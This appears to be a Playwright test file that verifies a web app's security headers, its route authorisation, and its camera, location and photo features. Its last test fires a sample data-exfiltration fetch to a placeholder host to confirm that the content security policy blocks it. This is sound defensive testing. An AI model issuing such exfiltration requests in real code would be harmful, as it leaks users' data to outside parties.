// F7: the headers are there, and camera, location, map and photos still work with them on.
import { expect, test } from '@playwright/test';
import { stubMap, takePhoto, watchHeaders } from './browser';

test.use({ permissions: ['geolocation'], geolocation: { latitude: 40.7192, longitude: -73.9522 }, launchOptions: { args: ['--use-gl=swiftshader'] } });

test('every page and API answer carries the headers', async ({ request }) => {
  for (const url of ['/', '/r', '/admin', '/api/store', '/api/jobs', '/manifest.webmanifest']) {
    const h = (await request.get(url)).headers();
    expect(h['content-security-policy'], url).toContain("frame-ancestors 'none'");
    expect(h['permissions-policy'], url).toContain('camera=(self), geolocation=(self)');
    expect(h['x-content-type-options'], url).toBe('nosniff');
    expect(h['x-powered-by'], url).toBeUndefined();
  }
});

test('the scheduled route refuses a visitor', async ({ request }) => { expect((await request.get('/api/jobs')).status()).toBe(401); });

test('camera, location, map and photo preview still work', async ({ context, page }) => {
  await stubMap(context);
  const headers = await watchHeaders(context);
  const styles: string[] = [];
  page.on('response', (r) => { if (r.url().includes('openfreemap')) styles.push(r.url()); });
  await page.goto('/admin');
  await page.getByRole('button', { name: 'Reset demo' }).click();
  await page.getByRole('dialog', { name: 'Reset the demo?' }).getByRole('button', { name: 'Reset demo' }).click();
  await expect(page.getByLabel('Live map').locator('canvas').first()).toBeVisible();
  await expect.poll(() => styles.length).toBeGreaterThan(0);

  await page.goto('/r/report');
  await expect(page.getByText(/^Location found/)).toBeVisible(); // real browser location, not the demo one
  // The test browser has no camera, so ask it what the page is allowed to use.
  expect(await page.evaluate(() => {
    const policy = (document as unknown as { featurePolicy: { allowsFeature(f: string): boolean } }).featurePolicy;
    return ['camera', 'geolocation', 'microphone'].map((f) => policy.allowsFeature(f));
  })).toEqual([true, true, false]);
  await takePhoto(page);
  const preview = page.getByAltText('Preview of your photo');
  await expect(preview).toBeVisible();
  expect(await preview.evaluate((i: HTMLImageElement) => i.naturalWidth)).toBeGreaterThan(0);
  headers.expectNothingBlocked();
});

test('the page cannot send data to an address the app does not use', async ({ page }) => {
  await page.goto('/');
  expect(await page.evaluate(() => fetch('https://example.com/?stolen=1', { mode: 'no-cors' }).then(() => 'sent', () => 'blocked'))).toBe('blocked');
});
